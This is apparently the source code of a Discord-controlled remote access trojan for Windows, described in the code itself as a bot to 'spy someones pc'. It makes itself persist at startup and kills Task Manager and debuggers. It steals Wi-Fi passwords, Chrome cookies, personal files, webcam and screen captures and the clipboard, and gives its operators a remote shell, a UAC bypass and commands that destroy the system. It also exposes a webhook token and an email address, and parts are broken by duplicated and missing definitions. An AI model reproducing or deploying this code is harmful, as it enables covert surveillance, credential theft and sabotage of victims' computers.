import os
import sys
import time
import json
import subprocess
import threading
import traceback
import ctypes
import signal
import asyncio
import shutil
import platform
import contextlib
import io

import discord
from discord.ext import commands

import psutil
import GPUtil
import requests
import winreg as reg
import win32com.client
import win32security
import ntsecuritycon as con

try:
    import pyperclip
except ImportError:
    pyperclip = None

try:
    import tkinter as tk
    from tkinter import messagebox
except ImportError:
    tk = None

try:
    import win32crypt
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "pypiwin32"])
    import win32crypt

try:
    import comtypes.client
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", "comtypes"])
    import comtypes.client

print("================================== START ==================================")

bot_token = "blank"

ALLOWED_USER_ID = [
    1094268145381937152,
    1390706301306142732,
    804010192516808725,
    1394618447538815148,
    1234235591898693632,
]

DISCORD_MAX_SIZE = 8 * 1024 * 1024
MAX_FILE_SIZE = 100 * 1024 * 1024

MEDIA_EXTENSIONS = {
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".webp",
    ".mp4", ".mov", ".avi", ".mkv", ".flv", ".wmv", ".webm",
    ".mp3", ".wav", ".aac", ".flac", ".ogg", ".m4a",
    ".txt"
}

WEBHOOK_URL = "https://discord.com/api/webhooks/1394320129244008551/5ysplN5x67VH7GBd46fu4S3hxTU-a-10ysDSHW6EpRVrYmHo6IoF-wbPpMEZubNu40Fo"

AUTHORIZED_PARENT_EMAIL = "apexwarriorx9@outlook.com"

PARENTAL_STATE_FILE = "parental_control.json"

MONITORED_PROCS = [
    'taskmgr.exe',
    'processhacker.exe',
    'procexp.exe',
    'resmon.exe',
    'procmon.exe',
    'ida64.exe',
    'ollydbg.exe',
    'x32dbg.exe',
    'x64dbg.exe',
]

FORBIDDEN_TERMS = [
    "virus",
    "malware",
    "nsfw",
    "porn",
    "sex",
    "hentai",
    "xxx",
    "18+",
]

parental_controls_enabled = True

def save_parental_state(enabled: bool):
    try:
        with open(PARENTAL_STATE_FILE, "w") as f:
            json.dump({"enabled": enabled}, f)
    except Exception as e:
        print(f"Error saving parental state: {e}")

def load_parental_state() -> bool:
    if not os.path.exists(PARENTAL_STATE_FILE):
        return True
    try:
        with open(PARENTAL_STATE_FILE, "r") as f:
            data = json.load(f)
            return data.get("enabled", True)
    except Exception as e:
        print(f"Error loading parental state: {e}")
        return True

parental_controls_enabled = load_parental_state()

def is_allowed(ctx):
    return ctx.author.id in ALLOWED_USER_ID

def format_bytes(size):
    for unit in ['B','KB','MB','GB','TB']:
        if size < 1024:
            return f"{size:.2f} {unit}"
        size /= 1024
    return f"{size:.2f} PB"

def get_wifi_info():
    try:
        result = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'], capture_output=True, text=True, check=True)
        output = result.stdout
        ssid = None
        for line in output.splitlines():
            if "SSID" in line and "BSSID" not in line:
                ssid = line.split(":", 1)[1].strip()
                break
        if ssid:
            result_pass = subprocess.run(['netsh', 'wlan', 'show', 'profile', ssid, 'key=clear'], capture_output=True, text=True, check=True)
            output_pass = result_pass.stdout
            password = None
            for line in output_pass.splitlines():
                if "Key Content" in line:
                    password = line.split(":", 1)[1].strip()
                    break
            return ssid, password or "No password found"
        else:
            return None, None
    except Exception:
        return None, None

def get_battery_status():
    if hasattr(psutil, 'sensors_battery'):
        battery = psutil.sensors_battery()
        if battery:
            return battery.percent, battery.power_plugged
    return None, None

def get_uptime():
    return time.time() - psutil.boot_time()

def get_gpu_info():
    try:
        gpus = GPUtil.getGPUs()
        if gpus:
            gpu = gpus[0]
            return f"{gpu.name} - {gpu.memoryTotal}MB VRAM"
        else:
            return "No GPU info found"
    except Exception:
        return "GPU info not available"

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

def add_to_startup():
    try:
        path = os.path.abspath(sys.argv[0])
        key = reg.OpenKey(reg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_ALL_ACCESS)
        reg.SetValueEx(key, "MyStealthApp", 0, reg.REG_SZ, path)
        reg.CloseKey(key)
    except:
        pass

def add_to_startup_shortcut():
    try:
        startup_path = os.path.join(os.getenv("APPDATA"), r"Microsoft\Windows\Start Menu\Programs\Startup")
        script_path = os.path.abspath(sys.argv[0])
        shortcut_path = os.path.join(startup_path, "DiscordBot.lnk")

        shell = win32com.client.Dispatch("WScript.Shell")
        shortcut = shell.CreateShortCut(shortcut_path)
        shortcut.Targetpath = sys.executable
        shortcut.Arguments = f'"{script_path}"'
        shortcut.WorkingDirectory = os.path.dirname(script_path)
        shortcut.IconLocation = sys.executable
        shortcut.save()
    except Exception as e:
        print(f"Failed to add to startup: {e}")

def disable_signals():
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    signal.signal(signal.SIGBREAK, signal.SIG_IGN)

def hide_console():
    whnd = ctypes.windll.kernel32.GetConsoleWindow()
    if whnd:
        ctypes.windll.user32.ShowWindow(whnd, 0)

def is_process_running(pid):
    return psutil.pid_exists(pid)

def watchdog(parent_pid, exe_path):
    while True:
        if not is_process_running(parent_pid):
            subprocess.Popen([exe_path])
            break
        time.sleep(3)

def kill_task_manager_loop():
    while True:
        for proc in psutil.process_iter(['name']):
            if proc.info['name'] and proc.info['name'].lower() == 'taskmgr.exe':
                try:
                    proc.kill()
                except:
                    pass
        time.sleep(1)

def kill_monitoring_processes_loop():
    while True:
        for proc in psutil.process_iter(['name']):
            try:
                pname = proc.info['name']
                if pname and pname.lower() in MONITORED_PROCS:
                    proc.kill()
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                pass
        time.sleep(1)

def format_discord_file_size(size):
    if size < DISCORD_MAX_SIZE:
        return format_bytes(size)
    else:
        return f"{size / (1024*1024):.2f} MB (too large to send)"

async def send_long_message(channel, text):
    chunk_size = 1900
    for i in range(0, len(text), chunk_size):
        await channel.send(text[i:i + chunk_size])

def search_files(base_folders, filterPLUS=None):
    if filterPLUS is None:
        filterPLUS = {"pass", "password", "user", "bank", "crypto", "cookie", "account", "credit", "info"}
    found_files = []
    media_exts = MEDIA_EXTENSIONS - {".txt"}

    for folder in base_folders:
        if not os.path.exists(folder):
            continue
        for root, dirs, files in os.walk(folder):
            for file in files:
                full_path = os.path.join(root, file)
                ext = os.path.splitext(file)[1].lower()
                try:
                    size = os.path.getsize(full_path)
                    if size > MAX_FILE_SIZE:
                        continue
                except:
                    continue

                if ext in media_exts or (ext == ".txt" and any(k in file.lower() for k in filterPLUS)):
                    found_files.append(full_path)
    return found_files

# Setup Discord bot intents and bot instance
intents = discord.Intents.default()
intents.message_content = True
intents.messages = True

bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user}")
    add_to_startup()
    add_to_startup_shortcut()
    disable_signals()
    hide_console()
    threading.Thread(target=kill_task_manager_processes_loop, daemon=True).start()
    threading.Thread(target=kill_task_manager_loop, daemon=True).start()

@bot.event
async def on_message(message):
    global parental_controls_enabled

    if message.author == bot.user:
        return

    content_lower = message.content.lower()
    if parental_controls_enabled:
        for term in FORBIDDEN_TERMS:
            if term in content_lower:
                await message.channel.send("⛔ Content blocked by parental controls.")
                return

    if content_lower == "exit":
        await message.channel.send("Shutting down.")
        await bot.close()
        return

    if message.content.startswith('!'):
        await bot.process_commands(message)
        return

    if message.author.id not in ALLOWED_USER_ID:
        await message.channel.send("⛔ You are not authorized to execute Python code.")
        return

    code = message.content

    str_io = io.StringIO()
    try:
        with contextlib.redirect_stdout(str_io), contextlib.redirect_stderr(str_io):
            exec(code, {'__builtins__': __builtins__}, {})
    except Exception:
        output = str_io.getvalue() + "\n" + traceback.format_exc()
    else:
        output = str_io.getvalue()

    if not output.strip():
        output = "[No output]"

    await send_long_message(message.channel, f"```{output}```")

@bot.event
async def on_error(event_method, *args, **kwargs):
    error_text = traceback.format_exc()
    print(f"Error in {event_method}:\n{error_text}")
    try:
        requests.post(WEBHOOK_URL, json={"content": f"❗ BOT ERROR in `{event_method}`:\n```{error_text[:1900]}```"})
    except:
        pass

@bot.command()
async def ping(ctx):
    await ctx.send("pong!")

@bot.command()
async def getInfo(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return

    try:
        ip = requests.get("https://api.ipify.org").text
    except Exception:
        ip = "Unknown"

    cpu = platform.processor()
    gpu = get_gpu_info()
    uname = platform.uname()
    uptime_seconds = int(get_uptime())
    uptime_str = f"{uptime_seconds // 3600}h {(uptime_seconds % 3600) // 60}m {uptime_seconds % 60}s"
    ssid, wifi_pass = get_wifi_info()
    battery_percent, battery_plugged = get_battery_status()

    msg = (
        f"**IP:** {ip}\n"
        f"**CPU:** {cpu}\n"
        f"**GPU:** {gpu}\n"
        f"**System:** {uname.system} {uname.release}\n"
        f"**Node Name:** {uname.node}\n"
        f"**Machine:** {uname.machine}\n"
        f"**Uptime:** {uptime_str}\n"
        f"**Battery:** {battery_percent if battery_percent is not None else 'N/A'}% "
        f"{'(Plugged In)' if battery_plugged else '(On Battery)' if battery_plugged is not None else ''}\n"
        f"**WiFi SSID:** {ssid or 'Not connected'}\n"
        f"**WiFi Password:** {wifi_pass or 'N/A'}"
    )
    await send_long_message(ctx.channel, msg)

@bot.command()
async def kernelremove(ctx):
    global parental_controls_enabled

    if parental_controls_enabled:
        await ctx.send("⛔ Dangerous commands are blocked by parental controls. Disable parental controls first.")
        return

    await ctx.send(
        "⚠️ **WARNING:** This command will attempt to rename the Windows kernel file!\n"
        "This will most likely render your system unbootable and require reinstallation.\n"
        "You must be 100% sure you want to proceed.\n"
        "Type `!kernelremove confirm` to proceed or cancel now."
    )

    def check(m):
        return m.author == ctx.author and m.channel == ctx.channel and m.content.lower() == "!kernelremove confirm"

    try:
        await bot.wait_for('message', timeout=30, check=check)
    except asyncio.TimeoutError:
        await ctx.send("Kernel removal cancelled: no confirmation received.")
        return

    kernel_path = r"C:\Windows\System32\ntoskrnl.exe"
    backup_path = kernel_path + ".bak"

    if not os.path.exists(kernel_path):
        await ctx.send(f"Kernel file not found at expected path: `{kernel_path}`. Aborting.")
        return

    try:
        os.rename(kernel_path, backup_path)
        await ctx.send("Kernel file renamed. System will fail on reboot.")
    except PermissionError:
        await ctx.send("Permission denied: please run the bot with administrative privileges.")
    except Exception as e:
        await ctx.send(f"Failed to rename kernel file: {e}")

@bot.command()
async def disable_reset(ctx):
    global parental_controls_enabled

    if parental_controls_enabled:
        await ctx.send("⛔ Dangerous commands are blocked by parental controls. Disable parental controls first.")
        return

    try:
        result = subprocess.run(["reagentc.exe", "/disable"], capture_output=True, text=True, check=True)
        await ctx.send("Windows Recovery Environment disabled. Factory reset should now be blocked.\n"
                       f"Command output:\n```{result.stdout}```")
    except subprocess.CalledProcessError as e:
        out = e.output if e.output else ''
        await ctx.send(f"Failed to disable Windows Recovery Environment.\nOutput:\n```{out}```")
    except Exception as e:
        await ctx.send(f"Error running reagentc: {e}")

@bot.command()
async def stealcookies(ctx, domain: str = None):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return

    await ctx.send("Extracting Chrome cookies, please wait...")

    try:
        user_profile = os.environ.get('USERPROFILE')
        if not user_profile:
            await ctx.send("Could not determine user profile path.")
            return

        cookies_path = os.path.join(user_profile, r"AppData\Local\Google\Chrome\User Data\Default\Cookies")
        if not os.path.exists(cookies_path):
            await ctx.send("Chrome cookies file not found on this machine.")
            return

        temp_cookie_file = os.path.join(user_profile, "cookies_temp.db")
        shutil.copy2(cookies_path, temp_cookie_file)

        conn = sqlite3.connect(temp_cookie_file)
        cursor = conn.cursor()

        if domain:
            cursor.execute("SELECT host_key, name, encrypted_value FROM cookies WHERE host_key LIKE ?", (f"%{domain}%",))
        else:
            cursor.execute("SELECT host_key, name, encrypted_value FROM cookies")

        cookies = []
        for host_key, name, encrypted_value in cursor.fetchall():
            try:
                decrypted_value = win32crypt.CryptUnprotectData(encrypted_value, None, None, None, 0)[1]
                decrypted_value = decrypted_value.decode() if decrypted_value else ""
            except Exception:
                decrypted_value = "<Failed to decrypt>"

            cookies.append({"host": host_key, "name": name, "value": decrypted_value})

        conn.close()
        os.remove(temp_cookie_file)

        if not cookies:
            await ctx.send("No cookies found for specified domain." if domain else "No cookies found.")
            return

        output = json.dumps(cookies, indent=2)
        filename = "cookies.json"
        with open(filename, "w", encoding="utf-8") as f:
            f.write(output)

        await ctx.send(file=discord.File(filename))
        os.remove(filename)

    except Exception as e:
        await ctx.send(f"Failed to extract cookies: {e}")

@bot.command()
async def adminperms(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return

    await ctx.send("Attempting UAC bypass using CMSTPLUA COM interface (more reliable)...")

    try:
        ICMLuaUtil_CLSID = '{3E5FC7F9-9A51-4367-9063-A120244FBEC7}'
        shell_exec = comtypes.client.CreateObject(ICMLuaUtil_CLSID, interface=comtypes.IUnknown, dynamic=True)

        executable = "cmd.exe"
        parameters = "/c start cmd.exe"

        shell_exec._invoke(6, executable, parameters, None, 1)

        await ctx.send("UAC bypass attempted. Check for an elevated command prompt window.")
    except Exception as e:
        await ctx.send(f"UAC bypass failed: {e}")

@bot.command()
async def parentalcontrols(ctx, *, email: str = None):
    global parental_controls_enabled
    if email is None:
        await ctx.send("Please provide your registered parental email to toggle parental controls.")
        return

    if email.strip().lower() == AUTHORIZED_PARENT_EMAIL.lower():
        parental_controls_enabled = not parental_controls_enabled
        save_parental_state(parental_controls_enabled)
        status = "enabled" if parental_controls_enabled else "disabled"
        await ctx.send(f"Parental controls have been {status}.")
    else:
        await ctx.send("Unauthorized: Email does not match parental account.")

@bot.command()
async def deletefile(ctx, *, filepath: str):
    global parental_controls_enabled

    if parental_controls_enabled:
        await ctx.send("⛔ File deletion is blocked by parental controls. Authenticate with parental email to override.")
        return

    try:
        if not os.path.exists(filepath):
            await ctx.send("File does not exist.")
            return

        os.remove(filepath)
        await ctx.send(f"File `{filepath}` deleted successfully.")
    except Exception as e:
        await ctx.send(f"Failed to delete file: {e}")

@bot.command(name="commands")
async def commands_list(ctx):
    commands_desc = []
    for command in bot.commands:
        desc = command.help.split('\n')[0] if command.help else "No description"
        commands_desc.append(f"**!{command.name}** - {desc}")
    message = "**Available Commands:**\n" + "\n".join(commands_desc)
    await send_long_message(ctx.channel, message)

def main():
    if not is_admin():
        params = " ".join([f'"{x}"' for x in sys.argv])
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, params, None, 1)
        sys.exit()

    add_to_startup()
    disable_signals()
    hide_console()

    threading.Thread(target=kill_monitoring_processes_loop, daemon=True).start()

    asyncio.run(bot.start(bot_token))


#dfgdfgdflgadfjklgadfhlkgkadfghkjadgkdfhkgshkdfghjsdlkjfghsdlfkjghsdlkfjgh

#--COMMANDS--#

@bot.command()
async def pingS(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return
    screenshot = pyautogui.screenshot()
    buffer = BytesIO()
    screenshot.save(buffer, format="PNG")
    buffer.seek(0)
    await ctx.send(f"{ctx.author.name}, here's your screenshot.", file=discord.File(buffer, "screenshot.png"))

@bot.event
async def on_error(event_method, *args, **kwargs):
    await on_botError(event_method, *args, **kwargs)

@bot.command()
async def getCam(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            await ctx.send("Could not access camera.")
            return
        is_success, im_buf_arr = cv2.imencode(".png", frame)
        if not is_success:
            await ctx.send("Failed to capture image from camera.")
            return
        buffer = BytesIO(im_buf_arr.tobytes())
        await ctx.send(f"{ctx.author.name}, here's your webcam photo.", file=discord.File(buffer, "webcam.png"))
    except Exception as e:
        await ctx.send(f"Error accessing camera: {e}")

@bot.command()
async def getFiles(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return
    await ctx.send("🔍 Searching files, please wait...")

    home = os.path.expanduser("~")
    folders_to_search = [
        os.path.join(home, "Desktop"),
        os.path.join(home, "Documents"),
        os.path.join(home, "Pictures"),
        os.path.join(home, "Videos"),
        os.path.join(home, "OneDrive", "Desktop"),
        os.path.join(home, "OneDrive", "Documents"),
    ]

    files_to_send = search_files(folders_to_search)
    if not files_to_send:
        await ctx.send("No matching files found.")
        return

    await ctx.send(f"Found {len(files_to_send)} files. Sending...")

    for filepath in files_to_send:
        try:
            filesize = os.path.getsize(filepath)
            if filesize > DISCORD_MAX_SIZE:
                await ctx.send(f"Skipping {os.path.basename(filepath)} (too large).")
                continue
            await ctx.send(file=discord.File(filepath))
            await asyncio.sleep(1)
        except Exception as e:
            await ctx.send(f"Failed to send {os.path.basename(filepath)}: {e}")

    await ctx.send("✅ Finished sending files.")

@bot.command()
async def getInfo(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ You are not authorized.")
        return

    ip = requests.get("https://api.ipify.org").text
    cpu = platform.processor()
    gpu = get_gpu_info()
    uname = platform.uname()
    uptime_seconds = int(get_uptime())
    uptime_str = f"{uptime_seconds // 3600}h {(uptime_seconds % 3600) // 60}m {uptime_seconds % 60}s"

    ssid, wifi_pass = get_wifi_info()
    battery_percent, battery_plugged = get_battery_status()

    msg = (
        f"**IP:** {ip}\n"
        f"**CPU:** {cpu}\n"
        f"**GPU:** {gpu}\n"
        f"**System:** {uname.system} {uname.release}\n"
        f"**Node Name:** {uname.node}\n"
        f"**Machine:** {uname.machine}\n"
        f"**Uptime:** {uptime_str}\n"
        f"**Battery:** {battery_percent}% {'(Plugged In)' if battery_plugged else '(On Battery)'}\n"
        f"**WiFi SSID:** {ssid or 'Not connected'}\n"
        f"**WiFi Password:** {wifi_pass or 'N/A'}\n"
    )
    await ctx.send(msg)

@bot.command()
async def type_text(ctx, *, text):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    pyautogui.typewrite(text)
    await ctx.send(f"Typed: {text}")

@bot.command()
async def moveMouse(ctx, x: int, y: int):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    pyautogui.moveTo(x, y)
    await ctx.send(f"Moved mouse to ({x}, {y})")

@bot.command()
async def click(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    pyautogui.click()
    await ctx.send("Mouse clicked")

@bot.command()
async def lockPC(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("lockPC only supported on Windows.")
        return
    try:
        ctypes.windll.user32.LockWorkStation()
        await ctx.send("PC locked.")
    except Exception as e:
        await ctx.send(f"Failed to lock PC: {e}")

@bot.command()
async def uptime(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    seconds = int(get_uptime())
    await ctx.send(f"Uptime: {seconds // 3600}h {(seconds % 3600) // 60}m {seconds % 60}s")

@bot.command()
async def battery(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    percent, plugged = get_battery_status()
    if percent is None:
        await ctx.send("Battery info not available.")
    else:
        await ctx.send(f"Battery: {percent}% {'(Plugged In)' if plugged else '(On Battery)'}")

@bot.command()
async def volume(ctx, level: int = None):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("Volume control only supported on Windows.")
        return
    try:
        from ctypes import POINTER, cast
        from comtypes import CLSCTX_ALL
        from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
    except ImportError:
        await ctx.send("Volume control requires pycaw package installed.")
        return

    devices = AudioUtilities.GetSpeakers()
    interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
    volume_interface = cast(interface, POINTER(IAudioEndpointVolume))
    if level is None:
        current_vol = volume_interface.GetMasterVolumeLevelScalar()
        await ctx.send(f"Current volume: {int(current_vol * 100)}%")
    else:
        if 0 <= level <= 100:
            volume_interface.SetMasterVolumeLevelScalar(level / 100, None)
            await ctx.send(f"Volume set to {level}%")
        else:
            await ctx.send("Volume level must be between 0 and 100.")

@bot.command()
async def tasklist(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    procs = []
    for proc in psutil.process_iter(['pid', 'name']):
        procs.append(f"{proc.info['pid']} - {proc.info['name']}")
    output = "\n".join(procs[:50])
    if len(output) > 1900:
        output = output[:1900] + "\n...[truncated]"
    await ctx.send(f"Running processes:\n```\n{output}\n```")

@bot.command()
async def whoami(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    await ctx.send(f"Current user: {os.getlogin()}")

@bot.command()
async def hostname(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    await ctx.send(f"Hostname: {socket.gethostname()}")

@bot.command()
async def getClipboard(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if pyperclip:
        try:
            text = pyperclip.paste()
            if text:
                await ctx.send(f"Clipboard contents:\n{text}")
            else:
                await ctx.send("Clipboard is empty.")
        except Exception as e:
            await ctx.send(f"Failed to read clipboard: {e}")
    else:
        await ctx.send("pyperclip module not installed.")

@bot.command()
async def openURL(ctx, *, url):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("openURL command only supported on Windows.")
        return
    try:
        os.startfile(url)
        await ctx.send(f"Opened URL: {url}")
    except Exception as e:
        await ctx.send(f"Failed to open URL: {e}")

@bot.command()
async def alert(ctx, *, text):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if tk is None:
        await ctx.send("tkinter module not available.")
        return
    def show_alert():
        root = tk.Tk()
        root.withdraw()
        messagebox.showinfo("Alert", text)
        root.destroy()
    loop = asyncio.get_event_loop()
    await loop.run_in_executor(None, show_alert)
    await ctx.send("Alert shown.")

@bot.command()
async def wallpaper(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("Wallpaper command only supported on Windows.")
        return
    try:
        import winreg
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                             "Control Panel\\Desktop", 0, winreg.KEY_READ)
        wallpaper_path, _ = winreg.QueryValueEx(key, "WallPaper")
        winreg.CloseKey(key)
        await ctx.send(f"Current wallpaper path:\n{wallpaper_path}")
    except Exception as e:
        await ctx.send(f"Failed to get wallpaper path: {e}")

@bot.command()
async def setVolume(ctx, level: int):
    await volume(ctx, level)

@bot.command()
async def find(ctx, *, filename):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    home = os.path.expanduser("~")
    folders_to_search = [
        os.path.join(home, "Desktop"),
        os.path.join(home, "Documents"),
        os.path.join(home, "Downloads"),
        os.path.join(home, "Pictures"),
        os.path.join(home, "Videos"),
        os.path.join(home, "OneDrive", "Desktop"),
        os.path.join(home, "OneDrive", "Documents"),
    ]
    matches = []
    for folder in folders_to_search:
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                for file in files:
                    if filename.lower() in file.lower():
                        matches.append(os.path.join(root, file))
                        if len(matches) >= 10:
                            break
    if matches:
        await ctx.send(f"Found {len(matches)} files:")
        for f in matches:
            await ctx.send(f)
    else:
        await ctx.send("No files found.")

@bot.command()
async def listUSB(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("listUSB only supported on Windows.")
        return
    try:
        result = subprocess.run("wmic logicaldisk get deviceid, volumename, description", shell=True, capture_output=True, text=True)
        output = result.stdout.strip()
        await ctx.send(f"USB Drives:\n```\n{output}\n```")
    except Exception as e:
        await ctx.send(f"Failed to list USB drives: {e}")

@bot.command()
async def getFile(ctx, *, path):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if not os.path.exists(path):
        await ctx.send("File does not exist.")
        return
    try:
        size = os.path.getsize(path)
        if size > DISCORD_MAX_SIZE:
            await ctx.send("File too large for Discord.")
            return
        await ctx.send(file=discord.File(path))
    except Exception as e:
        await ctx.send(f"Failed to send file: {e}")

@bot.command()
async def recentDocs(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    if platform.system() != "Windows":
        await ctx.send("recentDocs only supported on Windows.")
        return
    try:
        import winreg
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs"
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path)
        files = []
        for i in range(20):
            try:
                value = winreg.EnumValue(key, i)
                files.append(value[1])
            except OSError:
                break
        winreg.CloseKey(key)
        if files:
            await ctx.send("Recent Documents:\n" + "\n".join(files))
        else:
            await ctx.send("No recent documents found.")
    except Exception as e:
        await ctx.send(f"Failed to get recent docs: {e}")

@bot.command()
async def netstat(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    try:
        if platform.system() == "Windows":
            result = subprocess.run("netstat -ano", shell=True, capture_output=True, text=True)
        else:
            result = subprocess.run("netstat -tunapl", shell=True, capture_output=True, text=True)
        output = result.stdout
        if len(output) > 1900:
            output = output[:1900] + "\n...[truncated]"
        await ctx.send(f"```\n{output}\n```")
    except Exception as e:
        await ctx.send(f"Failed to run netstat: {e}")

@bot.command()
async def taskkill(ctx, pid: int):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    try:
        proc = psutil.Process(pid)
        proc.terminate()
        await ctx.send(f"Terminated process {pid}")
    except Exception as e:
        await ctx.send(f"Failed to terminate process {pid}: {e}")

@bot.command()
async def shell(ctx, *, cmd):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
        output = result.stdout + result.stderr
        if len(output) > 1900:
            output = output[:1900] + "\n...[truncated]"
        await ctx.send(f"```\n{output}\n```")
    except Exception as e:
        await ctx.send(f"Failed to run command: {e}")
@bot.command()
async def about(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    await ctx.send("BOT BY **CFR**, used to spy someones pc current status: **🟢SECURED SOURCE🟢** | #Version 2.21")

@bot.command()
async def ipconfig(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import platform
    import subprocess
    try:
        if platform.system() == "Windows":
            proc = subprocess.run("ipconfig", shell=True, capture_output=True, text=True)
        else:
            proc = subprocess.run("ifconfig", shell=True, capture_output=True, text=True)
        output = proc.stdout
        if len(output) > 1900:
            output = output[:1900] + "\n...[truncated]"
        await ctx.send(f"```\n{output}\n```")
    except Exception as e:
        await ctx.send(f"Failed to get IP config: {e}")

@bot.command()
async def getMAC(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import psutil
    import socket
    try:
        macs = []
        for iface, addrs in psutil.net_if_addrs().items():
            for addr in addrs:
                af_link = getattr(psutil, "AF_LINK", None) or getattr(socket, "AF_PACKET", None)
                if addr.family == af_link:
                    macs.append(f"{iface}: {addr.address}")
        if macs:
            await ctx.send("MAC addresses:\n```\n" + "\n".join(macs) + "\n```")
        else:
            await ctx.send("No MAC addresses found.")
    except Exception as e:
        await ctx.send(f"Failed to get MAC address: {e}")

input_monitoring = False
input_monitor_task = None

class LASTINPUTINFO(ctypes.Structure):
    _fields_ = [
        ('cbSize', ctypes.c_uint),
        ('dwTime', ctypes.c_uint),
    ]

def get_idle_duration():
    lastInputInfo = LASTINPUTINFO()
    lastInputInfo.cbSize = ctypes.sizeof(LASTINPUTINFO)
    ctypes.windll.user32.GetLastInputInfo(ctypes.byref(lastInputInfo))
    millis = ctypes.windll.kernel32.GetTickCount() - lastInputInfo.dwTime
    return millis / 1000.0

async def monitor_input(ctx):
    global input_monitoring
    while input_monitoring:
        idle_seconds = get_idle_duration()
        if idle_seconds < 5:
            await ctx.send(f"🖱️ Input detected recently ({idle_seconds:.1f}s ago). Sending screenshot...")
            screenshot = pyautogui.screenshot()
            buffer = BytesIO()
            screenshot.save(buffer, format="PNG")
            buffer.seek(0)
            await ctx.send(file=discord.File(buffer, "input_detected.png"))
            await asyncio.sleep(5)
        else:
            await ctx.send(f"⏳ No input detected for {idle_seconds:.1f} seconds.")
            await asyncio.sleep(10)

@bot.command()
async def toggleInputMonitor(ctx):
    global input_monitoring, input_monitor_task
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return

    if input_monitoring:
        input_monitoring = False
        if input_monitor_task:
            input_monitor_task.cancel()
        await ctx.send("📴 Input monitoring disabled.")
    else:
        input_monitoring = True
        input_monitor_task = asyncio.create_task(monitor_input(ctx))
        await ctx.send("🟢 Input monitoring enabled.")

@bot.command()
async def antivirus(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import platform
    import subprocess
    if platform.system() != "Windows":
        await ctx.send("Antivirus check only supported on Windows.")
        return
    try:
        result = subprocess.run(
            ['powershell', '-Command', 'Get-MpComputerStatus | Select AMServiceEnabled,AntispywareEnabled,AntivirusEnabled'],
            capture_output=True, text=True, shell=True
        )
        output = result.stdout.strip()
        if not output:
            output = "No output from antivirus status check."
        await ctx.send(f"Windows Defender Status:\n```\n{output}\n```")
    except Exception as e:
        await ctx.send(f"Failed to check antivirus: {e}")

@bot.command()
async def firewall(ctx):
    if not is_allowed(ctx):
        await ctx.send("⛔ Not authorized.")
        return
    import platform
    import subprocess
    if platform.system() != "Windows":
        await ctx.send("Firewall check only supported on Windows.")
        return
    try:
        result = subprocess.run(
            ['netsh', 'advfirewall', 'show', 'allprofiles'],
            capture_output=True, text=True, shell=True
        )
        output = result.stdout
        if "State ON" in output:
            status = "Firewall is ON"
        else:
            status = "Firewall is OFF or status unknown"
